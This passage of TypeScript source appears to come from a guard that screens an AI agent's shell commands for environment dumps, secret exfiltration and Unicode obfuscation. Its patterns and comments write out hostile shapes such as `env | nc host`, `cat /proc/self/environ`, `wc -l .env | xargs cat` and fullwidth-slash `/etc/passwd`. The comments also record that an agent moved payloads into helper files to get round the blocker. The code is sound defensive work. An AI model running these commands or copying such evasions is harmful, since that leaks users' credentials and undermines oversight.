 * `docs/`, `*.example.*`, test fixtures, or a vendored upstream project. Those
 * files exist precisely to show what a credential looks like.
 */
const DOCUMENTATION_PATH_RE = /(?:^|[\\/])(?:docs?|man|examples?|samples?|fixtures?|testdata|__tests__|vendor|node_modules|third_party)(?:[\\/]|$)|(?:^|[\\/])[^\\/]*\.(?:example|sample|template)(?:\.[^\\/]+)?$|(?:^|[\\/])[^\\/]*(?:_test|_spec|_test_\w*)\.\w+$|\.(?:md|mdx|rst|adoc)$/i;

/** True when `path` is documentation/example/fixture context. */
export function isDocumentationPath(path: string | undefined): boolean {
  if (!path) return false;
  return DOCUMENTATION_PATH_RE.test(normalizePath(path));
}

/**
 * Does this tool input carry secret material?
 *
 * `opts.path` lets callers pass the write/edit target so documentation and
 * fixture files are not flagged for containing example credentials. Without it
 * the behaviour is unchanged.
 */
export function hasSecretMaterial(
  value: unknown,
  opts?: { path?: string; skipDocumentation?: boolean }
): boolean {
  if (opts?.skipDocumentation !== false && isDocumentationPath(opts?.path)) {
    // Still catch the one shape that a doc file must never carry: a real private
    // key block. Everything else in a doc is illustrative by definition.
    const text = typeof value === "string" ? value : JSON.stringify(value ?? "");
    return /-----BEGIN [A-Z ]*PRIVATE KEY-----/.test(text);
  }
  return hasSecretMaterialInner(value);
}

function hasSecretMaterialInner(value: unknown): boolean {
  if (value == null) return false;
  if (typeof value === "string") {
    // Content semantics, not command semantics: a bare digest in a write payload
    // is normal file content, not an exfiltration attempt. contentHasSecret
    // keeps that distinction via the engine's own rules.
    return contentHasSecret(value);
  }
  if (typeof value !== "object") return false;
  for (const [key, item] of Object.entries(value as Record<string, unknown>)) {
    if (SECRET_KEY_RE.test(key) || hasSecretMaterialInner(item)) return true;
  }
  return false;
}

export function checkObfuscation(command: string): string | undefined {
  // 0.13.3 -- typography is not obfuscation.
  //
  // This used to reject any string whose NFKC form differed, which is every
  // string containing an ellipsis, a curly quote, an em dash or a non-breaking
  // space. Two real sessions were blocked for putting `Loading…` and `layout…`
  // into a heredoc: ordinary UI copy with no evasion value.
  //
  // The replacement rule comes from measuring every code point that NFKC
  // actually changes in the ranges that matter (1,427 of them), then grouping by
  // what the change PRODUCES:
  //
  //   produces ASCII alphanumerics  862   Ａ->A ﬁ->fi ²->2 ª->a Ĳ->IJ   BLOCK
  //   produces ASCII punctuation    565   ／->/ ＼->\ ｜->| ，->,        BLOCK
  //   produces other ASCII          565   …->...  NBSP->space             ALLOW
  //
  // Only the first two can smuggle a command NAME past a reader. Everything in
  // the third category is invisible whitespace or ordinary typography: an
  // ellipsis does not become `env`, and the consumers of this check normalise
  // with NFKC anyway, so text that becomes a command is judged as that command.
  //
  // Measured detail worth keeping: em dash, curly quotes, arrows, bullets,
  // guillemets and CJK punctuation are NFKC-STABLE, so they never triggered
  // this rule at all. Only the ellipsis and NBSP among "typography" do.
  const nfkc = command.normalize("NFKC");
  if (nfkc !== command) {
    for (const ch of new Set(command)) {
      const mapped = ch.normalize("NFKC");
      if (mapped === ch) continue;
      // 1. The mapping introduces an alphanumeric: a name can be disguised.
      if (/[A-Za-z0-9_]/.test(mapped)) {
        return "command rejected: Unicode normalization variance detected (possible obfuscation)";
      }
      // 2. A fullwidth ASCII form. U+FF01..U+FF5E exist to render ASCII glyphs
      //    with different width, so any of them standing in for ASCII is a
      //    lookalike. These map to PUNCTUATION (／->/), which clause 1 misses,
      //    and `echo ／etc／passwd` is the obvious use.
      const cp = ch.codePointAt(0)!;
      if (cp >= 0xff01 && cp <= 0xff5e) {
        return "command rejected: Unicode normalization variance detected (possible obfuscation)";
      }
    }
  }
  if (SUSPICIOUS_CONTROL_RE.test(command)) {
    return "command rejected: hidden/control characters detected (possible obfuscation)";
  }
  return undefined;
}

function containsWord(text: string, word: string): boolean {
  return new RegExp(`\\b${word}\\b`).test(text);
}

/**
 * Commands that print the WHOLE environment when given no operand.
 *
 * `printenv PATH` and `env FOO=1 cmd` are targeted and stay allowed; only the
 * no-operand form exposes every secret at once, which is what the rule is for.
 */
const ENV_LISTING = new Set(["env", "printenv", "set", "export", "declare", "typeset"]);

/** Shell keywords that precede a command without being one. */
const SHELL_KEYWORDS = new Set([
  "if", "then", "else", "elif", "fi", "do", "done", "while", "until",
  "for", "in", "case", "esac", "select", "function", "time", "!", "{", "}",
]);

/** `NAME=value` — an assignment, not an operand. */
function isAssignment(word: string): boolean {
  return /^[A-Za-z_][A-Za-z0-9_]*=/.test(word);
}

/**
 * `compgen -v` / `compgen -A export` print variable NAMES, never values. That is
 * exactly the shape leakguard's own error message recommends as the safe
 * alternative, so it must not be blocked by the rule it is the remedy for.
 */
function isNamesOnlyCompgen(args: string[]): boolean {
  return args.some((a) => a === "-v" || a === "-A" || a === "export" || a === "variable");
}

/**
 * Does this pipeline reduce the dump to a count before printing it?
 *
 * `env | wc -l` prints a number, never a value, and the block message tells the
 * agent to "ask for a count" — so blocking it contradicted the advice and left no
 * legal move. Only a sink that emits a COUNT of its input qualifies, and only when
 * it is the last stage, so `env | wc -l | tee x` still blocks. Enumerated rather
 * than matched loosely: `wc -c` on the whole dump is a size, not a count of lines,
 * and every other tool here can echo what it was given.
 */
function reducesDumpToCount(segment: string): boolean {
  const pieces = splitUnquotedPipes(segment);
  if (pieces.length < 2) return false;

  const last = pieces[pieces.length - 1]!;
  // A count/names sink does not print the dump. Both shapes below were checked
  // against a real shell, not assumed, and both are the remedy the block message
  // itself offers ("Need a count, a yes/no, or the key NAMES?").
  //
  //   env | wc -l                 a count
  //   env | grep -o '^ENGRAM'     the NAMES only
  //   env | cut -d= -f1           the NAMES only
  //   env | sort                  reorders the dump  -> still a dump
  //   env | grep -i secret        prints VALUES     -> still a dump
  //
  // Measured: `printenv | grep -o '^ENGRAM[A-Z_]*'` and `env | cut -d= -f1` were
  // blocked while the same message recommended them, which is the failure mode
  // this project keeps paying for -- advice that the enforcement contradicts.
  if (reducesToNamesOnly(last)) return true;

  // The sink stage must be a BARE `wc` invocation. Anything else in it might
  // print the dump regardless of `wc`: `env | (wc -l; env)` printed everything
  // and `env | wc -l | cat` stacked another stage. Reject shell syntax outright
  // rather than reason about which combinations stay safe.
  if (/[;&|<>()`]/.test(last)) return false;
  if (!/^\s*wc\s/.test(last)) return false;

  const sink = commandWords(last).find((w) => !SHELL_KEYWORDS.has(w.word));
  if (!sink) return false;
  const base = sink.word.split("/").pop() ?? sink.word;
  if (base !== "wc") return false;

  // `-l` is the only operand that counts lines; `-c`/`-m` measure bytes/chars
  // and `-w` counts words. All of those still describe the dump without
  // printing it, but only line/word counts are what the message offers, and
  // keeping the set tiny is what stops this from becoming a hole.
  return sink.args.some((a) => a === "-l" || a === "-w");
}

/**
 * Does this pipeline stage emit variable NAMES only, never values?
 *
 * Deliberately two verbs, judged on their parsed operands rather than on the
 * text, because the text is where the mistakes live:
 *
 *   grep -o '^[A-Z_]*='        anchored, no wildcard before the `=`
 *   grep -o '^ENGRAM[A-Z_]*'   a prefix, no `=` at all
 *   cut -d= -f1                field 1, no byte range and no second field
 *
 * `grep -o 'secret'` prints the VALUE of a matching line's text, so it is not a
 * names-only sink; `grep -i secret` is not `-o` at all and prints whole lines.
 * Anything unrecognised returns false, which keeps the dump blocked.
 */
function reducesToNamesOnly(last: string): boolean {
  if (/[;&|<>()`]/.test(last)) return false;

  const sink = commandWords(last).find((w) => !SHELL_KEYWORDS.has(w.word));
  if (!sink) return false;
  const base = sink.word.split("/").pop() ?? sink.word;
  const args = sink.args;

  if (base === "grep" || base === "egrep") {
    if (!args.some((a) => /^-[a-zA-Z]*o[a-zA-Z]*$/.test(a) || a === "--only-matching")) return false;
    // The pattern is the first non-flag operand. `isNamesOnlyPattern` already
    // encodes what "names only" means for a grep pattern, and is shared with the
    // sensitive-path layer precisely so the two cannot drift.
    const pattern = args.find((a) => !a.startsWith("-"));
    return pattern !== undefined && isNamesOnlyPattern(pattern);
  }

  if (base === "cut") {
    // `cut -d= -f1`: field 1 of a `NAME=value` line is the name. `-c` selects
    // CHARACTERS, which reaches past the `=` whatever the field list says, so it
    // is rejected outright; `-f1-2` / `-f1,2` include the value side.
    if (args.some((a) => /^-[a-zA-Z]*c[a-zA-Z]*$/.test(a))) return false;
    const at = args.findIndex((a) => a === "-f");
    const field = args.find((a) => /^-f./.test(a))?.slice(2) ?? (at === -1 ? undefined : args[at + 1]);
    return field === "1";
  }

  return false;
}

/**
 * Does this shell SOURCE segment print the whole environment?
 *
 * Judged on command position, not on a separator regex, because `|` inside a
 * quoted pattern is alternation and `|` between commands is a pipe. Only the
 * lexer can tell them apart.
 *
 * The builtins are not interchangeable and were verified against a real shell
 * rather than assumed:
 *
 *   set                 prints every variable        DUMP
 *   set -o              prints shell OPTIONS only    allowed
 *   set -o pipefail     prints nothing               allowed
 *   export              prints every exported var    DUMP
 *   export -p           same as bare export          DUMP
 *   export FOO=1        prints nothing               allowed
 *   export -n FOO       prints nothing               allowed
 *   printenv PATH       prints one variable          allowed
 *   env FOO=1 cmd       runs cmd                     allowed
 */
function segmentDumpsEnv(segment: string): boolean {
  const words = commandWords(segment);

  for (let i = 0; i < words.length; i++) {
    let { word, args } = words[i]!;
    let base = (word.split("/").pop() ?? word).toLowerCase();

    // Step through command wrappers so `sudo env`, `env env`, `nice env` and
    // `xargs env` are judged on the command they actually run.
    //
    // This delegates to the shared unwrapWord rather than keeping a second
    // copy: the local version skipped flags but NOT their values, so
    // `sudo -u deploy env` and `timeout 5 env` stepped to `deploy` / `5` and the
    // dump was never seen. Two implementations of one rule is how the copies
    // drifted in the first place.
    const unwrapped = unwrapWord(word, args);
    word = unwrapped.word;
    args = unwrapped.args;
    base = (word.split("/").pop() ?? word).toLowerCase();

    if (base === "compgen" && isNamesOnlyCompgen(args)) continue;

    // `cat /proc/self/environ` prints every variable, NUL separated.
    if (
      base === "cat" &&
      args.some((a) => a.includes("/proc/self/environ") || a.includes("/proc/1/environ"))
    ) {
      return true;
    }

    if (base === "set") {
      // Any argument makes `set` an option change or a positional-parameter
      // assignment, none of which print variables.
      if (args.length === 0) return true;
      continue;
    }

    if (base === "export" || base === "declare" || base === "typeset") {
      // Verified against a real shell (see the table on segmentDumpsEnv):
      //   export            prints every exported value   DUMP
      //   export -p         same as bare export           DUMP
      //   export FOO=1      prints nothing                allowed
      //   export -n FOO     prints nothing                allowed
      //   declare -x        prints every exported value   DUMP
      //   declare -p        prints every value            DUMP
      //   declare -p NAME   prints THAT value             DUMP
      //   declare -x FOO=1  prints nothing                allowed
      // So `-p` is a print flag whatever follows it, and a bare no-flag list is
      // also a print. Only an assignment or a name with no print flag is silent.
      const operands = args.filter((a) => !a.startsWith("-"));
      const assignments = operands.filter(isAssignment);
      const names = operands.filter((a) => !isAssignment(a));
      const printFlag = args.some((a) => /^-[a-zA-Z]*p[a-zA-Z]*$/.test(a));
      const exportFlag = args.some((a) => /^-[a-zA-Z]*x[a-zA-Z]*$/.test(a));

      if (printFlag) return true; // `-p` prints, with or without a name
      if (assignments.length > 0) continue; // `export FOO=1` is silent
      if (names.length > 0) {
        // `declare -x NAME` is silent; `declare -x` alone dumps. Bash's `export
        // NAME` is also silent, which is the common case.
        if (base === "export") continue;
        if (exportFlag && names.length > 0) continue;
        continue;
      }
      if (args.length === 0) return true;
      if (exportFlag) return true; // bare `declare -x` dumps
      continue;
    }

    if (!ENV_LISTING.has(base)) continue;

    // A non-flag operand means a targeted read (`printenv PATH`) or a command to
    // run (`env FOO=1 ls`), not a dump.
    const operands = args.filter((a) => !a.startsWith("-") && !isAssignment(a));
    if (operands.length > 0) continue;

    return true;
  }
  return false;
}

/** Split on unquoted `|`, so a pattern's alternation is not a pipeline. */
function splitUnquotedPipes(segment: string): string[] {
  const out: string[] = [];
  let buf = "";
  let quote: string | null = null;

  for (let i = 0; i < segment.length; i++) {
    const ch = segment[i]!;
    if (ch === "\\" && i + 1 < segment.length) {
      buf += ch + segment[i + 1]!;
      i++;
      continue;
    }
    if (quote) {
      if (ch === quote) quote = null;
      buf += ch;
      continue;
    }
    if (ch === "'" || ch === '"') {
      quote = ch;
      buf += ch;
      continue;
    }
    if (ch === "|") {
      // `||` is a logical OR, not a pipeline.
      if (segment[i + 1] === "|") {
        buf += "||";
        i++;
        continue;
      }
      out.push(buf);
      buf = "";
      continue;
    }
    buf += ch;
  }
  out.push(buf);
  return out;
}

/**
 * True when text produced by an earlier command is piped into a shell — the
 * shape `echo '<env dump>' | sh`, where the dump is in the echoed string rather
 * than in command position. The upstream literal is checked AFTER dequoting,
 * because a shell will re-lex it.
 */
function pipesEnvTextIntoShell(segment: string): boolean {
  const pieces = splitUnquotedPipes(segment);
  if (pieces.length < 2) return false;

  for (let i = 1; i < pieces.length; i++) {
    const sink = commandWords(pieces[i]!).find((w) => !SHELL_KEYWORDS.has(w.word));
    if (!sink) continue;
    const base = sink.word.split("/").pop() ?? sink.word;
    if (!SHELLS.has(base)) continue;

    const upstream = pieces[i - 1]!.replace(/['"]/g, "").toLowerCase();
    if (ENV_DUMP_RE.test(upstream)) return true;
  }
  return false;
}

/**
 * The environment-dump verdict, evaluated over shell SOURCE only.
 *
 * Heredoc bodies are dropped first (a heredoc body is a script, not shell
 * source), then every segment a shell will actually execute is judged — the
 * outer command plus the argument of `ssh HOST '…'`, `sh -c '…'` and
 * `docker exec C sh -c '…'`.
 *
 * See core/shell-lex.ts for why quoting alone is the wrong boundary.
 */
export function dumpsEnvironment(command: string): boolean {
  const walk = walkShellSource(stripHeredocBodies(command));
  for (const segment of walk.segments) {
    // A count of the dump is not the dump. Checked before the dump rule because
    // `env | wc -l` legitimately contains `env` in command position.
    if (reducesDumpToCount(segment)) continue;
    if (segmentDumpsEnv(segment)) return true;
    if (pipesEnvTextIntoShell(segment)) return true;
  }
  // A heredoc handed to a shell is a script, so its body is source after all.
  for (const body of heredocsFedToShell(command)) {
    if (dumpsEnvironment(body)) return true;
  }
  // A truncated walk examined only part of the command, so "nothing found" is
  // not "nothing there". Only a deliberately huge command reaches this; treat it
  // as a dump rather than let a budget exhaustion read as clean.
  return walk.exhausted;
}

export function checkBashExfil(command: string): string | undefined {
  const normalized = command.normalize("NFKC");
  const deobfuscated = normalized.replace(/\\(.)/g, "$1").replace(/['"]/g, "");
  const lower = normalized.toLowerCase();
  const deobfuscatedLower = deobfuscated.toLowerCase();

  // 0.13.3 -- judge shell SOURCE, not quoted data.
  //
  // ENV_DUMP_RE anchors on `|`, and `|` is both the shell pipe and the
  // alternation separator inside a quoted pattern. Measured in thr_mrmkkepqyz:
  // 4 of 7 blocks were `rg -n "rpiv set|rpiv delete"` and CLI usage strings —
  // quoted data that no shell will ever execute. The 0.13.2 fix for the
  // `ssh h 'env | nc host'` bypass made it worse by also testing the DEQUOTED
  // copy, which turned every quoted `set` into a dump.
  //
  // The correct boundary is not quoting, it is whether the shell runs the text:
  // a heredoc body is data, an argument to rg is data, but the argument of
  // `ssh HOST '…'` and `sh -c '…'` is source. core/shell-lex.ts draws that line; see
  // the reasoning there. Both the raw and dequoted spellings are still judged,
  // now restricted to segments a shell executes.
  if (dumpsEnvironment(normalized)) {
    return "command attempts to dump environment variables";
  }

  // 0.13.2 fix B -- expanding a credential into a LOCAL container is not egress.
  //
  // `docker exec app sh -c 'curl -H "Authorization: Bearer $KEY"'` interpolates
  // the key inside a container on this machine, for a host the caller already
  // controls. Nothing crosses a network boundary the caller chose. Treating it
  // as exfiltration blocked the ordinary way to run an authenticated request
  // inside one's own stack, and the workaround was a script -- i.e. the guard
  // taught a bypass. `ssh`-as-transport is NOT local: the argv string is what
  // the remote host receives, so only `docker exec`/`podman exec` plus an inner
  // shell qualifies.
  // `ssh` makes the expansion remote: the argv string is what the remote host
  // receives, so `ssh h 'docker exec app sh -c "... $KEY"'` puts the value on
  // the wire even though a container appears in the chain. Only a dispatch that
  // never leaves this machine qualifies as local.
  const overSsh = /(?:^|[;&|(]|\s)ssh\s/.test(deobfuscatedLower);
  const localContainerDispatch =
    !overSsh &&
    /\b(?:docker|podman)\s+exec\b/.test(deobfuscatedLower) &&
    /\b(?:sh|bash|zsh|dash|ksh)\b\s+-[a-z]*c\b/.test(deobfuscatedLower);

  if (SENSITIVE_EXPANSION_RE.test(command)) {
    if (!localContainerDispatch) {
      return "command references sensitive environment variable names";
    }
    // Local dispatch: fall through. A sensitive PATH still blocks below, since
    // the file would have to be read.
  }

  const hasEncodeTool = [...ENCODE_TOOLS].some((t) => containsWord(deobfuscatedLower, t));
  if (hasEncodeTool && (lower.includes("|") || lower.includes(">") || lower.includes("<"))) {
    if (commandHasSecret(command)) {
      return "command attempts to transform or smuggle secret-looking material";
    }
  }

  // An exfil tool must appear as an INVOCATION, not as a word in prose. A commit
  // message, a heredoc and a changelog entry all contain "ssh" and "curl" as
  // ordinary English; `cat > file <<'EOF'` is not a network operation.
  //
  // Judged by the LEXER, matching the egress rule — see core/egress.ts for the
  // measurement. The regex ran against a DEQUOTED copy, where a separator inside
  // a quoted argument is indistinguishable from a real one, so this blocked
  // `rg -n "start; curl upload" --glob '!.env' docs.md .env.example`: a search for
  // the words "curl" and "upload" in a doc, next to a path whose NAME contains
  // `.env`. No network, no secret, blocked. The quoted-text bug 0.13.3 removed
  // from the env-dump rule had survived here one layer over.
  if (hasEgressInvocation(command)) {
    // A secret key name, or an env dump, next to a real egress invocation.
    // `set`/`export` alone is not exfiltration: `export` in prose, or exporting
    // an unrelated variable, has no secret in it. Require a key that names a
    // credential, which SECRET_KEY_RE already establishes.
    //
    // SENSITIVE_PATH_RE runs against a Go-template-stripped copy: a template
    // field like `{{.Config.Env}}` is a property, not a file, and matching it
    // blocked `docker inspect --format` as secret exfiltration.
    //
    // Names-only reads are removed first. `grep -o '^[A-Z_]*=' .env` proves a
    // variable exists without printing any value -- and it is the exact remedy
    // leakguard recommends in its own block message. Judging it with the same
    // rule as `cat .env` left the model no legal move, so the advice and the
    // enforcement disagreed. Every other mention of the path still blocks.
    const judged = withoutGoTemplates(command);
    if (isNamesOnlyInspection(command)) return undefined;

    // Judge the sensitive-path mention PER SEGMENT a shell actually executes.
    //
    // `withoutMetadataCommands` returns null for a segment made only of metadata
    // verbs — the case where no content can leave. It used to be applied to the
    // WHOLE command, so `ssh h 'ls -la config.env'` was still judged as one line
    // containing `ssh` (not metadata) and the path survived. The remote payload
    // never got the exemption, which is why `ssh` plus any sensitive path word
    // blocked ordinary git work: 33 of 79 blocks in one real session were this
    // shape, and the model responded by moving payloads into helper files.
    //
    // `shellSourceSegments` already descends into `ssh HOST '…'`, `sh -c '…'`
    // and heredocs fed to a shell, so this judges exactly the strings a shell
    // runs.
    const pathRisk = shellSourceSegments(judged).some((seg) => {
      // Judge what the shell will RESOLVE, not prose it will print. A quoted
      // span is data: `git commit -m "token lives in .picoclaw/.security.yml"`
      // and `echo "the bot token lives in …"` name the file without touching
      // it. This is the same quoted-data bug 0.13.3 removed from the env-dump
      // rule, surviving one layer over in the path test — measured: 28 of 33
      // remaining exfil blocks were prose, and the model's response was to move
      // its payloads into helper files to get around the blocker.
      const operands = withoutQuotedData(seg);
      if (!SENSITIVE_PATH_RE.test(operands)) return false;
      // A metadata-only segment (every verb reports attributes) cannot carry
      // content either.
      return withoutMetadataCommands(operands) !== null;
    });
    // The `Authorization`-style header name is not itself the secret; only the
    // value is. With a local container dispatch and no sensitive path, what is
    // left is a header name plus an expansion that never left this machine --
    // UNLESS the local container is instructed to reach an outside host, which
    // is the same exfiltration with one extra hop. Loopback/RFC1918 targets and
    // `@-` (stdin) are the ordinary internal shapes.
    // A local container that is told to reach an outside host is exfiltration
    // with one extra hop. Internal targets are the ordinary shape and must not
    // count: loopback, RFC1918 literals, and internal service names
    // (`*.internal`, `*.local`, single-label hosts like `api`).
    const URL_HOST_RE = new RegExp("\\b(?:https?|ftp)://([^/:\\s?#]+)", "i");
    // Internal targets are the ordinary shape and must not count: RFC1918 and
    // loopback literals, `*.internal` / `*.local` suffixes, and single-label
    // service names (`ingress`, `api`, `bifrost`) which cannot resolve publicly.
    const INTERNAL_HOST_RE = new RegExp(
      "^(?:localhost|127\\.[0-9.]+|10\\.[0-9.]+|192\\.168\\.[0-9.]+|172\\.(?:1[6-9]|2\\d|3[01])\\.[0-9.]+)$" +
        "|(?:^|\\.)(?:internal|local|localhost|svc)$" +
        "|^[a-z][a-z0-9-]*$",
      "i"
    );
    const urlHost = URL_HOST_RE.exec(judged)?.[1];
    const urlHostIsOutside = urlHost ? !INTERNAL_HOST_RE.test(urlHost) : false;
    const OUTSIDE_NC_RE = new RegExp("\\b(?:nc|netcat|ncat|socat)\\s+(?!localhost|127\\.)\\S+\\s+\\d+", "i");
    const reachesOutside = urlHostIsOutside || OUTSIDE_NC_RE.test(judged);
    // A NAME is not a credential. `grep -iv -E "token|key|secret"` filters a
    // listing; `echo "field name: token"` prints a word. Neither carries a value,
    // so neither can leak one. `hasNamedSecretValue` is the same key set with a
    // value that survived the placeholder test — a shape match on `dummy`,
    // `present` or `str` is a word, not a credential.
    const nameRisk = (hasNamedSecretValue(judged) && !localContainerDispatch) ||
                     (localContainerDispatch && reachesOutside);

    if (nameRisk || pathRisk) {
      return "command combines network discovery/transfer with sensitive material";
    }
  }

  return undefined;
}

/**
 * Blank out quoted spans and trailing `#` comments, leaving only the text the
 * shell will actually RESOLVE as arguments.
 *
 * This is not "ignore quotes" — quoting is exactly what makes a string data. The
 * exfil path test ran on the raw segment, so a path named inside a commit
 * message, an `echo` banner, or a `sed` script counted as a file being read.
 * 28 of the 33 remaining exfil blocks in one measured session were this shape.
 *
 * Command substitution inside double quotes is NOT stripped: `"$(cat f)"` runs,
 * and the lexer already recurses into it, so it reaches this function as its own
 * segment.
 */
export function withoutQuotedData(segment: string): string {
  let out = "";
  let i = 0;
  while (i < segment.length) {
    const ch = segment[i]!;
    if (ch === "\\") {
      out += segment.slice(i, i + 2);
      i += 2;
      continue;
    }
    if (ch === "'" || ch === '"') {
      const close = segment.indexOf(ch, i + 1);
      out += " ";
      i = close === -1 ? segment.length : close + 1;
      continue;
    }
    // A `#` at a word boundary starts a comment; the rest is not executed.
    if (ch === "#" && (i === 0 || /\s/.test(segment[i - 1]!))) break;
    out += ch;
    i += 1;
  }
  return out;
}

/**
 * Commands that report METADATA about a path: existence, size, mode, owner,
 * line count, git tracking. None of them open the file's contents.
 *
 * This list exists because the block message itself recommends exactly this
 * shape ("name the file without opening it, a count, a yes/no check") and the
 * path layer then blocked it: `stat -c %a auth.json`, `wc -l .env`, `ls .env`,
 * `git ls-files .env`, `test -f .env` all returned "references protected path".
 * Advice that the enforcement refuses is worse than no advice — it spends a turn
 * and teaches the model that the message cannot be trusted.
 *
 * Kept deliberately tight: these are commands whose OUTPUT cannot contain file
 * content. Anything that can print a line goes through the normal transform
 * check.
 */
export const METADATA_ONLY_COMMANDS = new Set([
  "ls", "stat", "file", "readlink", "realpath", "du", "wc", "test", "[",
  "basename", "dirname", "df", "find",
  // `echo`/`printf` print their own arguments. They cannot open a file, so a
  // path named to them is a path being NAMED — the case this allowlist exists
  // for. `test -f .env && echo present` was blocked as exfiltration because
  // `echo` counted as a verb that reads.
  "echo", "printf",
]);

/**
 * `git` subcommands that report where a path is tracked without printing its
 * contents. `git show` / `git cat-file` are NOT here: they print blobs.
 */
export const GIT_METADATA_SUBCOMMANDS = new Set([
  "ls-files", "check-ignore", "check-attr", "status", "diff", "log", "rev-parse",
  "has-ignore", "cat-file-e", "whatchanged",
]);

/**
 * Verbs that re-introduce arbitrary commands from a pipeline or a string, so a
 * metadata verb earlier in the line proves nothing about what runs later.
 *
 * `wc -l .env | xargs cat` is the shape: `wc` prints "3 .env", and `xargs` turns
 * that into `cat 3 .env` — the metadata step was just a way to smuggle the path
 * past the allowlist.
 */
export const REINTRODUCES_COMMAND_RE = /(?:^|[;|&\s])(?:xargs|eval|exec|parallel)(?:[\s;|&]|$)|\bsh\s+-[a-z]*c\b|\bbash\s+-[a-z]*c\b/;

/**
 * Strip the metadata commands from a command so the remaining words are judged
 * as usual. Returns null when nothing readable remains (the whole command was a
 * metadata query, which is the shape the remedy recommends) or when the command
 * can re-introduce a command from its own output, in which case the allowlist
 * does not apply.
 */
function withoutMetadataCommands(command: string): string | null {
  // A command that re-introduces commands from its own output gets judged IN
  // FULL: the metadata verb earlier in the line proves nothing about what runs
  // later, so nothing may be stripped.
  if (REINTRODUCES_COMMAND_RE.test(command)) return command;
  const words = commandWords(command);
  if (words.length === 0) return null;
  let kept = 0;
  const parts: string[] = [];
  for (const w of words) {
    const base = (w.word.split("/").pop() ?? w.word).toLowerCase();
    if (base === "git") {
      const sub = (w.args[0] ?? "").toLowerCase();
      if (GIT_METADATA_SUBCOMMANDS.has(sub)) continue;
      kept++;
      parts.push([w.word, ...w.args].join(" "));
      continue;
    }
    if (METADATA_ONLY_COMMANDS.has(base)) continue;
    kept++;
    parts.push([w.word, ...w.args].join(" "));
  }
  if (kept === 0) return null;
  return parts.join(" ; ");
}

export function checkBashWords(command: string, cwd: string, mode: "max" | "basic" | "auto" | "off"): string | undefined {
  const words = shellWords(command.normalize("NFKC"));

  for (const word of words) {
    const baseWord = word.toLowerCase().split("/").pop() ?? word.toLowerCase();

    if (CRITICAL_UTILITIES.has(baseWord)) {
      return `command uses critical system utility: ${baseWord}`;
    }

    if (PERMISSION_COMMANDS.has(baseWord)) {
      const danger = permissionChangeDanger(baseWord, words);
      if (danger) return danger;
    }
  }

  // The path layer runs on the command with metadata-only verbs REMOVED, so
  // `ls -l .env` and `test -f .env` pass while `cat .env` and `ls .env | xargs
  // cat` still block. A command made entirely of metadata verbs leaves nothing
  // to read, so it cannot leak.
  // Judge every segment a shell actually runs, not just the outer line.
  //
  // `ssh HOST 'ls -la f'` is a metadata query, but the outer segment is `ssh`,
  // which is not metadata — so stripping metadata verbs from the WHOLE command
  // left `ssh …` behind and the path still blocked. The remote payload never got
  // the exemption, which is why `ssh` plus any sensitive path was the single
  // largest block category in one real session. `shellSourceSegments` descends
  // into `ssh HOST '…'`, `sh -c '…'` and heredocs fed to a shell.
  // A heredoc whose reader is NOT a shell is data the caller wrote, and the
  // body's path words are not files this command resolves. `cat > x.ts <<'TS'`
  // containing `.env` in a test fixture read as a sensitive-path read, which is
  // how 7 of the commands measured in one session were blocked: the model was
  // blocked from writing the very test that would prove the blocker wrong.
  //
  // Stripping is safe because the shell-fed case is walked as its own segment:
  // `sh <<EOF … cat .env … EOF` produces the segment `sh <<EOF\ncat .env\nEOF`,
  // whose path words are then judged. Verified before relying on it: that case
  // still blocks after this change (the regression test asserts both halves).
  const segments = shellSourceSegments(command.normalize("NFKC"));
  // Bodies fed to a shell are stripped from the segment too, and then re-added
  // as their own segment below, so the path rule still judges them. Without
  // this the `sh <<EOF` half of the heredoc distinction was lost: the segment
  // kept its body in one place and lost it in the other, and `sh <<EOF cat .env
  // EOF` stopped blocking while the adversarial suite still expected it to.
  const shellFedBodies = heredocsFedToShell(command.normalize("NFKC"));
  for (const [i, segment] of segments.entries()) {
    // A names-only read proves a variable EXISTS without emitting anything after
    // the `=`: `grep -o '^[A-Z_]*=' .env`. This is the remedy the block message
    // recommends, and checkBashExfil already honours it — but this layer did not,
    // so the advice and the path check disagreed and the model had no legal move.
    if (isNamesOnlyInspection(segment)) continue;
    // When the walk found an inner script, the OUTER segment is a transport
    // (`ssh HOST '…'`, `sh -c '…'`) whose quoted payload is already its own
    // segment. Judging the outer raw double-counts the payload against `ssh`,
    // which is not a metadata verb, so the payload never gets the exemption it
    // earned. Strip only the dispatcher's quoted data; every other segment is
    // judged raw, so `cat '.env'` and `scp .env host:` still block.
    const isDispatcherOuter = segments.length > 1 && i === 0;
    // A heredoc body that is data carries no command, so judge only the line
    // that declared it. A shell-fed body is judged as its own segment instead,
    // added by the loop below.
    const judgedSegment = isDispatcherOuter
      ? withoutQuotedData(segment)
      : stripHeredocBodies(segment);
    const reason = judgePathSegment(judgedSegment, cwd, mode);
    if (reason) return reason;
  }

  // A heredoc handed to a shell is a script, so its body is judged as source.
  for (const body of shellFedBodies) {
    const reason = judgePathSegment(body, cwd, mode);
    if (reason) return reason;
  }
  return undefined;
}

/**
 * Index of the search-pattern operand in a search command's words, or -1.
 *
 * Only the bare verbs are recognised, and only when the pattern is positional.
 * `grep -f FILE` / `--file=FILE` read the pattern FROM a file, so the operand is
 * a real read and nothing is exempted.
 */
function searchPatternOperandIndex(words: string[]): number {
  const SEARCH_VERBS = new Set(["grep", "egrep", "fgrep", "rg", "ag", "ack"]);
  const first = (words[0] ?? "").toLowerCase().split("/").pop() ?? "";
  if (!SEARCH_VERBS.has(first)) return -1;
  // `-f` makes the PATTERN come from a file; `-F` is fixed-strings and harmless.
  if (words.some((w) => w === "-f" || w === "--file" || w.startsWith("--file=") || /^-[a-zA-Z]*f[a-zA-Z]*$/.test(w))) {
    return -1;
  }
  for (let i = 1; i < words.length; i++) {
    const w = words[i]!;
    if (w.startsWith("-")) {
      // `-e PATTERN` marks the pattern explicitly; its value is one.
      if (w === "-e" || w === "--regexp") return i + 1 < words.length ? i + 1 : -1;
      continue;
    }
    return i;
  }
  return -1;
}

/**
 * Path rules for one executed segment. Returns undefined when the segment is
 * made entirely of metadata verbs, which is the shape that cannot carry
 * content.
 */
function judgePathSegment(segment: string, cwd: string, mode: "max" | "basic" | "auto" | "off"): string | undefined {
  const judged = withoutMetadataCommands(segment);
  if (judged !== null) {
    const judgedWords = shellWords(judged.normalize("NFKC"));
    // A search tool's PATTERN operand is a needle, not a file it opens:
    // `grep -rn "credentials.json" src/` looks FOR that string, and blocking it
    // leaves no way to find where a credential store is referenced -- measured,
    // 4 of 36 unique blocked commands in one session were this shape
    // (`auth.json`, `process.env`, `API.Key`, `.pem`).
    //
